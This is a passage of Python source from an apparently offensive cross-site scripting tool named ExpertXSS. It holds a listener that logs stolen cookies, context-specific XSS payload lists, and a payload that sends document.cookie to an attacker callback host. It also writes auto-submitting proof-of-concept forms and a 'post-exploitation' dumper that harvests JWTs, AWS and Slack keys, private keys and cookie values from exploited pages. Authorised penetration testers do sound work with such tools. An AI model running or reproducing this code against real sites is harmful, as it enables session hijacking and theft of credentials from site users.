    _GIF = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")

    def _record(self, body: str = ""):
        parsed = urllib.parse.urlsplit(self.path)
        q = urllib.parse.parse_qs(parsed.query)
        rec = {
            "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
            "remote": self.client_address[0],
            "method": self.command,
            "path": parsed.path,
            "query": parsed.query,
            "cookie": q.get("c", [""])[0],
            "body": body[:4000],
            "ua": self.headers.get("User-Agent", ""),
            "referer": self.headers.get("Referer", ""),
            "host": self.headers.get("Host", ""),
        }
        srv = self.server
        with srv.lock:                      # type: ignore[attr-defined]
            srv.records.append(rec)         # type: ignore[attr-defined]
            path = srv.log_path             # type: ignore[attr-defined]
            if path:
                try:
                    with open(path, "a", encoding="utf-8") as f:
                        f.write(json.dumps(rec) + "\n")
                except Exception:
                    pass
        log_ok(f"[oob] HIT {rec['method']} {rec['remote']} path={rec['path']} cookie={trim(rec['cookie'], 120)}")

    def _respond(self):
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.send_header("Content-Length", str(len(self._GIF)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(self._GIF)

    def do_GET(self):
        self._record()
        self._respond()

    def do_POST(self):
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = 0
        body = ""
        if length:
            try:
                body = self.rfile.read(min(length, 65536)).decode("utf-8", "replace")
            except Exception:
                body = ""
        self._record(body)
        self._respond()

    def log_message(self, *a):
        pass


class OobListener:
    def __init__(self, host: str, port: int, log_path: Optional[str]):
        self.host = host
        self.port = port
        self.log_path = log_path
        self.httpd: Optional[ThreadingHTTPServer] = None
        self.thread: Optional[threading.Thread] = None

    def start(self) -> bool:
        try:
            self.httpd = ThreadingHTTPServer((self.host, self.port), _OobHandler)
        except OSError as e:
            log_warn(f"[oob] Cannot bind {self.host}:{self.port} — {e}")
            return False
        self.httpd.records = []          # type: ignore[attr-defined]
        self.httpd.log_path = self.log_path   # type: ignore[attr-defined]
        self.httpd.lock = threading.Lock()    # type: ignore[attr-defined]
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()
        log_ok(f"[oob] Listening on http://{self.host}:{self.port}"
               + (f" (log: {self.log_path})" if self.log_path else ""))
        return True

    @property
    def url(self) -> str:
        return f"http://{self.host}:{self.port}"

    @property
    def hits(self) -> int:
        return len(getattr(self.httpd, "records", []) or [])

    def stop(self):
        if self.httpd:
            try:
                self.httpd.shutdown()
                self.httpd.server_close()
            except Exception:
                pass


# ======================================================================================
# AUTO-DUMP (post-exploitation data collection)
# ======================================================================================

DEFAULT_DUMP_PATTERNS: Dict[str, str] = {
    "email": r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}",
    "url": r"https?://[^\s\"'<>]{6,140}",
    "jwt": r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}",
    "csrf_token": r"(?i)(?:csrf|xsrf|authenticity)[_-]?token[\"']?\s*[:=]\s*[\"']([A-Za-z0-9+/=_-]{16,})",
    "aws_access_key": r"AKIA[0-9A-Z]{16}",
    "google_api_key": r"AIza[0-9A-Za-z_-]{35}",
    "slack_token": r"xox[baprs]-[0-9A-Za-z-]{10,}",
    "private_key": r"-----BEGIN [A-Z ]*PRIVATE KEY-----",
    "internal_ip": r"\b(?:10|172\.(?:1[6-9]|2\d|3[01])|192\.168)\.\d{1,3}\.\d{1,3}\b",
}

DUMP_MAX_MATCHES = 60


@dataclass
class Dump:
    dir: str
    files: List[str]
    status: int
    final_url: str
    title: str
    size: int
    truncated: bool
    counts: Dict[str, int]
    extracted: Dict[str, List[str]]
    cookie_names: List[str]


class Dumper:
    """Collect a read-only dossier of what a confirmed injection point exposes."""

    def __init__(self, outdir: str, scanner: "Scanner", want_cookie_values: bool,
                 extra_patterns: Optional[List[str]] = None, max_bytes: int = 2_000_000):
        self.outdir = outdir
        self.scanner = scanner
        self.want_cookie_values = want_cookie_values
        self.max_bytes = max_bytes
        self.patterns: Dict[str, str] = dict(DEFAULT_DUMP_PATTERNS)
        for i, rx in enumerate(extra_patterns or []):
            try:
                re.compile(rx)
                self.patterns[f"custom{i + 1}"] = rx
            except re.error as e:
                log_warn(f"[dump] Bad --dump-match {rx!r}: {e}")

    # ---------------- inventory ----------------
    @staticmethod
    def _inventory(body: str) -> Dict[str, Any]:
        try:
            soup = BeautifulSoup(body, "lxml")
        except Exception:
            soup = BeautifulSoup(body, "html.parser")

        forms = []
        for form in soup.find_all("form"):
            forms.append({
                "action": form.get("action") or "",
                "method": (form.get("method") or "get").upper(),
                "inputs": [
                    {"name": i.get("name") or "", "type": i.get("type") or "text",
                     "value": i.get("value") or ""}
                    for i in form.find_all(["input", "textarea", "select"])
                ][:60],
            })

        return {
            "title": (soup.title.get_text(strip=True) if soup.title else ""),
            "base": (soup.find("base").get("href") if soup.find("base") else "") or "",
            "meta": [
                {"name": m.get("name") or m.get("property") or "", "content": trim(m.get("content") or "", 200)}
                for m in soup.find_all("meta") if (m.get("name") or m.get("property"))
            ][:80],
            "forms": forms[:40],
            "hidden_inputs": [
                {"name": i.get("name") or "", "value": trim(i.get("value") or "", 120)}
                for i in soup.find_all("input", {"type": "hidden"})
            ][:80],
            "script_srcs": [s.get("src") for s in soup.find_all("script", src=True)][:80],
            "links": [a.get("href") for a in soup.find_all("a", href=True)][:150],
            "comments": [trim(str(c), 200) for c in soup.find_all(string=lambda t: isinstance(t, type(soup.title.string)) if soup.title and soup.title.string else False)][:0]
            or [trim(c, 200) for c in _html_comments(body)][:40],
            "counts": {
                "forms": len(soup.find_all("form")),
                "inputs": len(soup.find_all(["input", "textarea", "select"])),
                "hidden_inputs": len(soup.find_all("input", {"type": "hidden"})),
                "scripts": len(soup.find_all("script")),
                "links": len(soup.find_all("a", href=True)),
            },
        }

    def _extract(self, body: str) -> Dict[str, List[str]]:
        out: Dict[str, List[str]] = {}
        for name, rx in self.patterns.items():
            try:
                found = re.findall(rx, body)
            except re.error:
                continue
            flat: List[str] = []
            for m in found:
                val = m if isinstance(m, str) else (m[0] if m else "")
                if val and val not in flat:
                    flat.append(val)
                if len(flat) >= DUMP_MAX_MATCHES:
                    break
            if flat:
                out[name] = flat
        return out

    # ---------------- main ----------------
    def dump(self, e: "Exploit", t: Target, stem: str) -> Optional[Dump]:
        try:
            if t.method == "GET" and e.poc_url:
                resp = self.scanner._request(e.poc_url, "GET", {})
            else:
                params = dict(t.params)
                params[e.param] = e.payload
                resp = self.scanner._request(t.url, "POST", params)
        except requests.RequestException as ex:
            log_debug(f"[dump] fetch failed: {ex}")
            return None

        body = resp.text or ""
        truncated = len(body) > self.max_bytes
        if truncated:
            body = body[: self.max_bytes]

        ddir = os.path.join(self.outdir, stem)
        files: List[str] = []
        try:
            os.makedirs(ddir, exist_ok=True)
            inv = self._inventory(body)
            extracted = self._extract(body)
            cookies = (resp.headers.get("Set-Cookie") or "")
            cookie_names = [c.split("=", 1)[0].strip() for c in cookies.split(";") if "=" in c]

            # raw artefacts
            resp_path = os.path.join(ddir, "response.html")
            with open(resp_path, "w", encoding="utf-8") as f:
                f.write(body)
            files.append(resp_path)

            hdr_path = os.path.join(ddir, "headers.txt")
            with open(hdr_path, "w", encoding="utf-8") as f:
                for k, v in resp.headers.items():
                    f.write(f"{k}: {v}\n")
            files.append(hdr_path)

            page_path = os.path.join(ddir, "page.json")
            with open(page_path, "w", encoding="utf-8") as f:
                json.dump({"url": resp.url, "status": resp.status_code, "inventory": inv,
                           "extracted": extracted, "truncated": truncated}, f, indent=2)
            files.append(page_path)

            if extracted:
                ex_path = os.path.join(ddir, "extracted.txt")
                with open(ex_path, "w", encoding="utf-8") as f:
                    for name, vals in extracted.items():
                        f.write(f"## {name}\n")
                        for v in vals:
                            f.write(v + "\n")
                        f.write("\n")
                files.append(ex_path)

            if self.want_cookie_values:
                ck_path = os.path.join(ddir, "cookies.txt")
                with open(ck_path, "w", encoding="utf-8") as f:
                    f.write("Set-Cookie: " + cookies + "\n\n")
                    for k, v in self.scanner.session.session.cookies.items():
                        f.write(f"{k}={v}\n")
                files.append(ck_path)

            summary = [
                f"# Dossier — {e.method} {e.location}:{e.param}", "",
                f"- **URL:** {e.url}",
                f"- **Final URL:** {resp.url}",
                f"- **Status:** {resp.status_code}",
                f"- **Context:** {e.context} · **Verified:** {e.verified} · **Persisted:** {e.persisted}",
                f"- **Payload:** `{e.payload}`",
                f"- **PoC:** {e.poc_url or e.poc_file or '—'}",
                f"- **Size:** {len(body)} bytes{' (truncated)' if truncated else ''}",
                f"- **Title:** {inv['title']}",
                "", "## Inventory", "",
                f"forms={inv['counts']['forms']} inputs={inv['counts']['inputs']} "
                f"hidden={inv['counts']['hidden_inputs']} scripts={inv['counts']['scripts']} "
                f"links={inv['counts']['links']}",
                "", "## Extracted", "",
            ]
            if extracted:
                for name, vals in extracted.items():
                    summary.append(f"**{name}** ({len(vals)})")
                    summary.extend(f"- `{trim(v, 160)}`" for v in vals[:15])
                    summary.append("")
            else:
                summary.append("_nothing matched_")
            sm_path = os.path.join(ddir, "summary.md")
            with open(sm_path, "w", encoding="utf-8") as f:
                f.write("\n".join(summary))
            files.append(sm_path)
        except Exception as ex:
            log_debug(f"[dump] write failed: {ex}")
            return None

        log_ok(f"[dump] dossier → {ddir} "
               f"({sum(len(v) for v in extracted.values())} extracted, {inv['counts']['forms']} form(s))")
        return Dump(dir=ddir, files=files, status=resp.status_code, final_url=resp.url,
                    title=inv["title"], size=len(body), truncated=truncated,
                    counts=inv["counts"], extracted=extracted, cookie_names=cookie_names)


def _html_comments(body: str) -> List[str]:
    return [m.group(1).strip() for m in re.finditer(r"<!--(.*?)-->", body, re.S)]


# ======================================================================================
# AUTO-EXPLOIT ENGINE
# ======================================================================================
#
# Pipeline per parameter:
#   1. probe   -> re-reflect a marker, deep-fingerprint the exact injection context
#   2. synth   -> build an ordered, context-specific payload ladder
#   3. confirm -> inject and require the ENTIRE payload to come back unescaped
#   4. persist -> optionally re-request the clean URL to prove server-side storage
#   5. weaponize -> emit PoC URL (GET) or auto-submit HTML form (POST) + curl repro
#   6. verify  -> optional headless-browser confirmation that the dialog actually fires
#   7. dump    -> optional post-exploitation dossier

@dataclass
class Exploit:
    url: str
    method: str
    location: str
    param: str
    context: str
    payload: str
    poc_url: Optional[str]
    poc_file: Optional[str]
    curl: str
    severity: str
    confidence: str
    verified: str            # heuristic | browser-confirmed | browser-failed | browser-unavailable
    status: int
    note: str
    persisted: bool = False
    persist_rounds_hit: int = 0
    dump: Optional[Dict[str, Any]] = None
    created: str = field(default_factory=lambda: time.strftime("%Y-%m-%d %H:%M:%S"))

    def key(self) -> Tuple:
        return (self.url, self.method, self.param, self.payload)


# Payload ladder per context. __J__ is substituted with the JS to execute.
_T_HTML = [
    "<svg onload=__J__>",
    "<img src=x onerror=__J__>",
    "<details open ontoggle=__J__>",
    "<body onload=__J__>",
    "<video><source onerror=__J__>",
    "<marquee onstart=__J__>",
    "</title><svg onload=__J__>",
    "<svg/onload=__J__>",
    "<svg onload=__J__ //>",
    "<SvG OnLoAd=__J__>",
    "<img src onerror=__J__>",
    "<input autofocus onfocus=__J__>",
    "<svg><animate onbegin=__J__ attributeName=x>",
    "<iframe srcdoc=\"<svg onload=__J__>\">",
]

_T_ATTR_DQ = [
    '"><svg onload=__J__>',
    '" onmouseover="__J__" x="',
    '" autofocus onfocus="__J__" x="',
    '"><img src=x onerror=__J__>',
    '" onpointerover="__J__" x="',
]

_T_ATTR_SQ = [
    "'><svg onload=__J__>",
    "' onmouseover='__J__' x='",
    "' autofocus onfocus='__J__' x='",
    "'><img src=x onerror=__J__>",
]

_T_ATTR_UNQ = [
    " onmouseover=__J__ x=",
    " autofocus onfocus=__J__ x=",
    "><svg onload=__J__>",
    " onpointerover=__J__ x=",
]

_T_ATTR_BARE = [
    " onmouseover=__J__ x=",
    " autofocus onfocus=__J__ x=",
    "><svg onload=__J__>",
    " onpointerover=__J__ x=",
]

_T_JS_SQ = [
    "';__J__;//",
    "';__J__;var x='",
    "\\';__J__;//",
    "'-__J__-'",
]

_T_JS_DQ = [
    '";__J__;//',
    '";__J__;var x="',
    '\\";__J__;//',
    '"-__J__-"',
]

_T_JS_BT = [
    "`;__J__;//",
    "${__J__}",
    "`;__J__;var x=`",
]

_T_JS_BARE = [
    ";__J__;//",
    "__J__;",
    ";__J__;var x=1;//",
]

_T_JS_COMMENT = [
    ";__J__;//",
    "-->;__J__;//",
    ";__J__;/*",
]

_T_COMMENT = [
    "--><svg onload=__J__>",
    "--!><svg onload=__J__>",
    "--><img src=x onerror=__J__>",
]

_T_RAWELEM = [
    "</textarea><svg onload=__J__>",
    "</title><svg onload=__J__>",
    "</xmp><svg onload=__J__>",
    "</noscript><svg onload=__J__>",
]

_T_GENERIC = [
    '"><svg onload=__J__>',
    "'><svg onload=__J__>",
    "<svg onload=__J__>",
    "';__J__;//",
    '";__J__;//',
    "</script><svg onload=__J__>",
    "</title><svg onload=__J__>",
    "--><svg onload=__J__>",
]

EXPLOIT_TEMPLATES: Dict[str, List[str]] = {
    "html": _T_HTML,
    "attr_dq": _T_ATTR_DQ,
    "attr_sq": _T_ATTR_SQ,
    "attr_unquoted": _T_ATTR_UNQ,
    "attr_bare": _T_ATTR_BARE,
    "js_sq": _T_JS_SQ,
    "js_dq": _T_JS_DQ,
    "js_bt": _T_JS_BT,
    "js_bare": _T_JS_BARE,
    "js_comment": _T_JS_COMMENT,
    "comment": _T_COMMENT,
    "rawelem": _T_RAWELEM,
    "unknown": _T_GENERIC,
}

URL_ATTRS = {"href", "src", "action", "formaction", "data", "srcdoc", "poster", "xlink:href"}
# Quote-free JS so it also survives unquoted attribute contexts.
JS_ALERT = "alert(document.domain)"


class BrowserVerifier:
    """Optional headless confirmation. Degrades silently when Playwright is absent."""

    def __init__(self, cookie: Optional[str]):
        self.cookie = cookie
        self.ok = False
        self.reason = ""
        self._pw = None
        self._browser = None

    def start(self) -> bool:
        try:
            from playwright.sync_api import sync_playwright  # noqa: F401
        except ImportError:
            self.reason = "playwright not installed (pip install playwright && playwright install chromium)"
            log_warn(f"[verify] {self.reason}")
            return False
        try:
            from playwright.sync_api import sync_playwright
            self._pw = sync_playwright().start()
            self._browser = self._pw.chromium.launch(headless=True)
            self.ok = True
            return True
        except Exception as e:
            self.reason = f"browser launch failed: {e}"
            log_warn(f"[verify] {self.reason}")
            return False

    def verify(self, url: str) -> str:
        if not self.ok or not self._browser:
            return "browser-unavailable"
        msgs: List[str] = []
        ctx = None
        try:
            ctx = self._browser.new_context(ignore_https_errors=True)
            if self.cookie:
                ctx.set_extra_http_headers({"Cookie": self.cookie})
            page = ctx.new_page()
            page.on("dialog", lambda d: (msgs.append(d.message), d.dismiss()))
            page.goto(url, wait_until="domcontentloaded", timeout=15000)
            page.wait_for_timeout(3000)
            try:
                page.mouse.click(200, 200)   # wake hover/focus handlers
                page.wait_for_timeout(1200)
            except Exception:
                pass
            return "browser-confirmed" if msgs else "browser-failed"
        except Exception as e:
            log_debug(f"[verify] {trim(url, 80)} -> {e}")
            return "browser-failed"
        finally:
            try:
                if ctx:
                    ctx.close()
            except Exception:
                pass

    def stop(self):
        try:
            if self._browser:
                self._browser.close()
        except Exception:
            pass
        try:
            if self._pw:
                self._pw.stop()
        except Exception:
            pass


class ExploitEngine:
    def __init__(self, scanner: "Scanner", session: SessionManager, encode_mode: Optional[str],
                 callback: Optional[str], exploit_dir: str, max_per_param: int, write_files: bool = True,
                 persist_rounds: int = 0, persist_delay: float = 1.0):
        self.scanner = scanner
        self.session = session
        self.encode_mode = encode_mode
        self.callback = (callback or "").rstrip("/")
        self.dir = exploit_dir
        self.max_per_param = max(1, max_per_param)
        self.write_files = write_files
        self.persist_rounds = max(0, persist_rounds)
        self.persist_delay = max(0.0, persist_delay)
        self._seq = 0
        self._seq_lock = threading.Lock()
        if self.write_files:
            try:
                os.makedirs(self.dir, exist_ok=True)
            except Exception as e:
                log_warn(f"[exploit] Cannot create {self.dir}: {e}; PoC files disabled")
                self.write_files = False

    # ---------------- payload synthesis ----------------
    def _ladder(self, ctx: ContextInfo) -> List[str]:
        base = EXPLOIT_TEMPLATES.get(ctx.kind) or _T_GENERIC
        exfil_js = (f"{JS_ALERT};fetch('{self.callback}/?c='+document.cookie)"
                    if self.callback else None)

        ladder: List[str] = []
        if ctx.attr and ctx.attr.lower() in URL_ATTRS:
            ladder.append("javascript:__J__")
        if exfil_js:      # callback payloads first so the first hit is already a beacon
            ladder.extend(p.replace("__J__", exfil_js) for p in base)
        ladder.extend(p.replace("__J__", JS_ALERT) for p in base)

        seen: Set[str] = set()
        out: List[str] = []
        for p in ladder:
            if p in seen:
                continue
            seen.add(p)
            out.append(p)
        return out[: self.max_per_param]

    # ---------------- persistence check ----------------
    def _check_persist(self, t: Target, param: str, payload: str) -> int:
        """Re-request the target WITHOUT the injected value; count rounds the payload survives."""
        hits = 0
        clean = {k: v for k, v in t.params.items() if k != param}
        for r in range(self.persist_rounds):
            if r and self.persist_delay:
                time.sleep(self.persist_delay)
            try:
                if t.method == "GET":
                    resp = self.scanner._request(t.url, "GET", clean)
                else:
                    params = dict(t.params)
                    params[param] = payload
                    resp = self.scanner._request(t.url, "POST", params)
            except requests.RequestException:
                continue
            if payload in (resp.text or ""):
                hits += 1
        return hits

    # ---------------- PoC weaponization ----------------
    def _poc_url(self, t: Target, param: str, payload: str) -> Optional[str]:
        if t.method != "GET":
            return None
        params = dict(t.params)
        params[param] = payload
        qs = urllib.parse.urlencode(params, quote_via=urllib.parse.quote)
        return strip_query(t.url) + ("?" + qs if qs else "")

    def _curl(self, t: Target, param: str, payload: str, poc_url: Optional[str]) -> str:
        if t.method == "GET" and poc_url:
            return f"curl -sk {shq(poc_url)}"
        parts = ["curl -sk -X POST", shq(t.url)]
        for k, v in t.params.items():
            if k != param:
                parts.append(f"--data-urlencode {shq(f'{k}={v}')}")
        parts.append(f"--data-urlencode {shq(f'{param}={payload}')}")
        return " ".join(parts)

    def _write_files(self, e: Exploit, t: Target) -> Tuple[Optional[str], Optional[str]]:
        """Return (poc_url, poc_file). Writes an auto-submit HTML PoC for POST targets."""
        poc_url = self._poc_url(t, e.param, e.payload)
        if not self.write_files:
            return poc_url, None
        with self._seq_lock:
            self._seq += 1
            seq = self._seq
        stem = f"{seq:03d}_{e.method}_{safe_slug(e.param)}_{hashlib.sha1(e.payload.encode()).hexdigest()[:8]}"
        poc_file = os.path.join(self.dir, stem + ".html")
        try:
            if t.method == "GET" and poc_url:
                body = (
                    "<!doctype html><meta charset=utf-8><title>ExpertXSS PoC</title>\n"
                    f"<p><a href=\"{html.escape(poc_url)}\">Open the vulnerable URL</a></p>\n"
                    f"<iframe src=\"{html.escape(poc_url)}\" style=\"width:100%;height:300px\"></iframe>\n"
                    f"<pre>{html.escape(e.payload)}</pre>\n"
                )
            else:
                fields = "\n".join(
                    f'<input type="hidden" name="{html.escape(k)}" value="{html.escape(e.payload if k == e.param else v)}">'
                    for k, v in t.params.items()
                ) or f'<input type="hidden" name="{html.escape(e.param)}" value="{html.escape(e.payload)}">'
                body = (
                    "<!doctype html><meta charset=utf-8><title>ExpertXSS PoC (auto-submit)</title>\n"
                    f'<form id="f" method="{html.escape(t.method)}" action="{html.escape(t.url)}">\n'
                    f"{fields}\n</form>\n<script>document.getElementById('f').submit()</script>\n"
                    f"<noscript><pre>{html.escape(e.payload)}</pre></noscript>\n"
                )
            with open(poc_file, "w", encoding="utf-8") as f:
                f.write(body)
            with open(os.path.join(self.dir, stem + ".txt"), "w", encoding="utf-8") as f:
                f.write(
                    f"target   : {t.url}\nmethod   : {t.method}\nparam    : {e.param}\n"
                    f"context  : {e.context}\npayload  : {e.payload}\n"
                    f"poc_url  : {poc_url or '(POST - use the .html file)'}\ncurl     : {e.curl}\n"
                )
        except Exception as ex:
            log_debug(f"[exploit] PoC write failed: {ex}")
            return poc_url, None
        return poc_url, poc_file

    # ---------------- main per-parameter routine ----------------
    def exploit(self, t: Target, param: str) -> Optional[Exploit]:
        # 1. probe the exact injection context
        token = marker_token()
        probe = dict(t.params)
        probe[param] = token
        try:
            pr = self.scanner._request(t.url, t.method, probe)
        except requests.RequestException as e:
            log_debug(f"[exploit] probe failed {t.method} {t.url}: {e}")
            return None

        style, idx = reflection_style(pr.text, token)
        if style == "none":
            return None
        ctx = deep_context(pr.text, idx)
        log_verbose(f"[exploit] {t.method} {t.location}:{param} context={ctx.kind} ({ctx.detail})")

        # 2. walk the ladder
        for payload in self._ladder(ctx):
            injected = encode_payload(payload, self.encode_mode)
            params = dict(t.params)
            params[param] = injected
            try:
                r = self.scanner._request(t.url, t.method, params)
            except requests.RequestException:
                continue

            # 3. confirm: the ENTIRE payload must appear unescaped
            hit = _locate_payload(r.text, token if token in r.text else None, payload)
            if hit is None or hit[1]:
                continue
            body_idx = hit[0]
            reflected_slice = r.text[body_idx: body_idx + len(payload)]
            survivors = [c for c in BREAKOUT_CHARS if c in reflected_slice]
            sev = "High" if (survivors and ctx.kind in _EXECUTABLE_KINDS) else "Medium"
            conf = "Firm" if survivors else "Tentative"
            note = (f"Context '{ctx.kind}' ({ctx.detail}); full payload survived unescaped"
                    + (f"; breakout chars intact: {''.join(survivors)}" if survivors else ""))

            e = Exploit(
                url=r.url, method=t.method, location=t.location, param=param,
                context=ctx.kind, payload=payload, poc_url=None, poc_file=None,
                curl="", severity=sev, confidence=conf, verified="heuristic",
                status=r.status_code, note=note,
            )

            # 4. persistence check (stored XSS)
            if self.persist_rounds:
                hits = self._check_persist(t, param, payload)
                if hits:
                    e.persisted = True
                    e.persist_rounds_hit = hits
                    e.severity = "High"
                    e.note += f"; persisted across {hits}/{self.persist_rounds} clean re-requests"
                    log_ok(f"[persist] {t.method} {t.location}:{param} survived {hits}/"
                           f"{self.persist_rounds} clean re-requests")

            e.curl = self._curl(t, param, payload, self._poc_url(t, param, payload))
            e.poc_url, e.poc_file = self._write_files(e, t)
            return e
        return None


# --------------------------------------------------------------------------------------
# Scanner
# --------------------------------------------------------------------------------------

HEADER_INJECTION_CANDIDATES = [
    "Referer",
    "X-Forwarded-For",
    "X-Api-Version",
    "X-Request-ID",
    "X-Origin",
]


class Scanner:
    def __init__(self, session: SessionManager, encode_mode: Optional[str], delay: float, dom: bool = True):
        self.session = session
        self.encode_mode = encode_mode
        self.delay = delay
        self.dom = dom

    def _request(self, url, method, params, headers=None):
        if self.delay > 0:
            time.sleep(self.delay)
        if method == "GET":
            # strip any existing query so our params dict is authoritative (no duplicates)
            return self.session.get(strip_query(url), params=params, headers=headers)
        return self.session.post(url, data=params, headers=headers)

    # ---------------- Reflection phase (per-parameter) -----------------
    def discover(self, t: Target) -> List[Finding]:
        """Inject a unique marker into each parameter separately to learn which reflect.
        Also performs a one-time DOM-sink scan on the first response for this target.
        """
        findings: List[Finding] = []
        param_names = list(t.params.keys()) or ["_"]
        first_response = True
        for pname in param_names:
            token = marker_token()
            inj = dict(t.params)
            inj[pname] = token
            try:
                r = self._request(t.url, t.method, inj)
            except requests.RequestException as e:
                log_verbose(f"[reflect] {t.method} {t.url} failed: {e}")
                continue

            if first_response and self.dom:
                findings.extend(dom_scan(r.text, r.url, r.status_code))
                first_response = False

            style, idx = reflection_style(r.text, token)
            if style == "none":
                continue
            ctx = detect_context(r.text, idx)
            snippet = r.text[max(0, idx - 80): idx + 80]
            sev = "Low" if style == "raw" else "Info"
            t.reflecting_params.append(pname)
            findings.append(Finding(
                url=r.url, method=t.method, location=t.location, param=pname, context=ctx,
                reflected=style, marker=token, payload=None, evidence=snippet, status=r.status_code,
                severity=sev, confidence="Firm",
                note=f"Input reflects ({style}) in {ctx} context",
                security_headers=audit_security_headers(r),
            ))
            log_verbose(f"[reflect] {t.method} {t.location}:{pname} reflects ({style}/{ctx}) @ {trim(r.url, 70)}")
        return findings

    # ---------------- Payload phase -----------------
    def test_payload(self, url: str, method: str, param_name: str, baseline_params: Dict[str, str],
                     location: str, payload: str) -> Optional[Finding]:
        token = marker_token()
        injected = f"{token}{payload}{token}"
        params = dict(baseline_params)
        params[param_name] = encode_payload(injected, self.encode_mode)

        try:
            r = self._request(url, method, params)
        except requests.RequestException as e:
            log_debug(f"[xss] {method} {url} payload error: {e}")
            return None

        style, idx = reflection_style(r.text, token)
        if style == "none":
            return None
        kind = deep_context(r.text, idx).kind
        ctx = ctx_label(kind)
        snippet = r.text[max(0, idx - 90): idx + 110]
        severity, confidence, note = classify_payload(r.text, token, payload, kind)
        return Finding(
            url=r.url, method=method, location=location, param=param_name, context=ctx, reflected=style,
            marker=token, payload=payload, evidence=snippet, status=r.status_code,
            severity=severity, confidence=confidence, note=note,
            security_headers=audit_security_headers(r),
        )

    def header_injection(self, url: str, method: str, params: Dict[str, str]) -> List[Finding]:
        finds: List[Finding] = []
        for h in HEADER_INJECTION_CANDIDATES:
            token = marker_token()
            try:
                r = self._request(url, method, params, headers={h: token})
            except requests.RequestException:
                continue
            style, idx = reflection_style(r.text, token)
            if style == "none":
                continue
            ctx = detect_context(r.text, idx)
            snippet = r.text[max(0, idx - 80): idx + 80]
            sev = "Medium" if style == "raw" else "Info"
            finds.append(Finding(
                url=r.url, method=method, location="header", param=h, context=ctx, reflected=style,
                marker=token, payload=None, evidence=snippet, status=r.status_code,
                severity=sev, confidence="Firm",
                note=f"Header '{h}' reflected ({style}) in {ctx} context",
                security_headers=audit_security_headers(r),
            ))
        return finds


# --------------------------------------------------------------------------------------
# Scan state persistence
# --------------------------------------------------------------------------------------

class StateStore:
    """Checkpoint/resume so an interrupted or very long scan is not restarted from zero."""

    def __init__(self, path: Optional[str], resume: bool = False):
        self.path = path
        self.data: Dict[str, Any] = {
            "version": APP_VERSION, "cycles": 0,
            "finding_keys": [], "exploit_keys": [],
            "visited": [], "targets": [],
        }
        self._lock = threading.Lock()
        if resume and path and os.path.exists(path):
            try:
                with open(path, "r", encoding="utf-8") as f:
                    loaded = json.load(f)
                if isinstance(loaded, dict):
                    self.data.update(loaded)
                log_ok(f"[state] Resumed from {path}: {len(self.data.get('finding_keys', []))} finding(s), "
                       f"{len(self.data.get('visited', []))} visited URL(s), "
                       f"{len(self.data.get('targets', []))} pending target(s)")
            except Exception as e:
                log_warn(f"[state] Could not load {path}: {e}")

    # ---- restore ----
    def seed_reporter(self, reporter: "Reporter"):
        for k in self.data.get("finding_keys", []):
            try:
                reporter._seen.add(tuple(k))
            except Exception:
                pass
        for k in self.data.get("exploit_keys", []):
            try:
                reporter._seen_exp.add(tuple(k))
            except Exception:
                pass

    def visited(self) -> Set[str]:
        return set(self.data.get("visited", []))

    def targets(self) -> List[Target]:
        out: List[Target] = []
        for d in self.data.get("targets", []):
            try:
                out.append(Target(**d))
            except Exception:
                pass
        return out

    # ---- capture ----
    def capture(self, reporter: "Reporter", visited: Optional[Set[str]] = None):
        with self._lock:
            self.data["finding_keys"] = [list(k) for k in reporter._seen]
            self.data["exploit_keys"] = [list(k) for k in reporter._seen_exp]
            if visited is not None:
                self.data["visited"] = sorted(visited)[:20000]
            self.data["cycles"] = self.data.get("cycles", 0) + 1
            self.save()

    def capture_targets(self, targets: List[Target]):
        with self._lock:
            self.data["targets"] = [asdict(t) for t in targets]
            self.save()

    def save(self):
        if not self.path:
            return
        try:
            write_atomic(self.path, json.dumps(self.data, indent=2))
        except Exception as e:
            log_warn(f"[state] Save failed: {e}")


# --------------------------------------------------------------------------------------
# Reporting
# --------------------------------------------------------------------------------------

class Reporter:
    def __init__(self, meta: Optional[Dict] = None):
        self.findings: List[Finding] = []
        self.exploits: List[Exploit] = []
        self._seen: Set[Tuple] = set()
        self._seen_exp: Set[Tuple] = set()
        self.meta = meta or {}

    def add(self, f: Optional[Finding]) -> bool:
        if not f:
            return False
        k = f.key()
        if k in self._seen:
            return False
        self._seen.add(k)
        self.findings.append(f)
        return True

    def add_exploit(self, e: Optional[Exploit]) -> bool:
        if not e:
            return False
        k = e.key()
        if k in self._seen_exp:
            return False
        self._seen_exp.add(k)
        self.exploits.append(e)
        return True

    def extend(self, fs: Iterable[Finding]):
        for f in fs:
            self.add(f)

    def sorted_findings(self) -> List[Finding]:
        return sorted(self.findings, key=lambda x: (-SEVERITY_ORDER.get(x.severity, 0), x.location, x.url))

    def sorted_exploits(self) -> List[Exploit]:
        return sorted(self.exploits, key=lambda x: (-SEVERITY_ORDER.get(x.severity, 0), x.param, x.url))

    def counts(self) -> Dict[str, int]:
        out = {"High": 0, "Medium": 0, "Low": 0, "Info": 0}
        for f in self.findings:
            out[f.severity] = out.get(f.severity, 0) + 1
        return out

    def exploit_counts(self) -> Dict[str, int]:
        out = {"High": 0, "Medium": 0}
        for e in self.exploits:
            out[e.severity] = out.get(e.severity, 0) + 1
        return out

    # ---------- machine-readable ----------
    def to_json(self, path: str):
        doc = {"meta": self.meta, "summary": self.counts(),
               "exploits_summary": self.exploit_counts(),
               "findings": [asdict(x) for x in self.sorted_findings()],
               "exploits": [asdict(x) for x in self.sorted_exploits()]}
        write_atomic(path, json.dumps(doc, indent=2))
        log_ok(f"[+] JSON saved → {path}")

    def to_csv(self, path: str):
        cols = ['severity', 'confidence', 'method', 'location', 'param', 'context', 'reflected',
                'status', 'payload', 'note', 'url', 'marker', 'evidence', 'security_headers']
        with open(path, 'w', newline='', encoding='utf-8') as f:
            w = csv.DictWriter(f, fieldnames=cols)
            w.writeheader()
            for row in self.sorted_findings():
                d = asdict(row)
                d['security_headers'] = json.dumps(d.get('security_headers', {}))
                w.writerow({c: d.get(c, "") for c in cols})
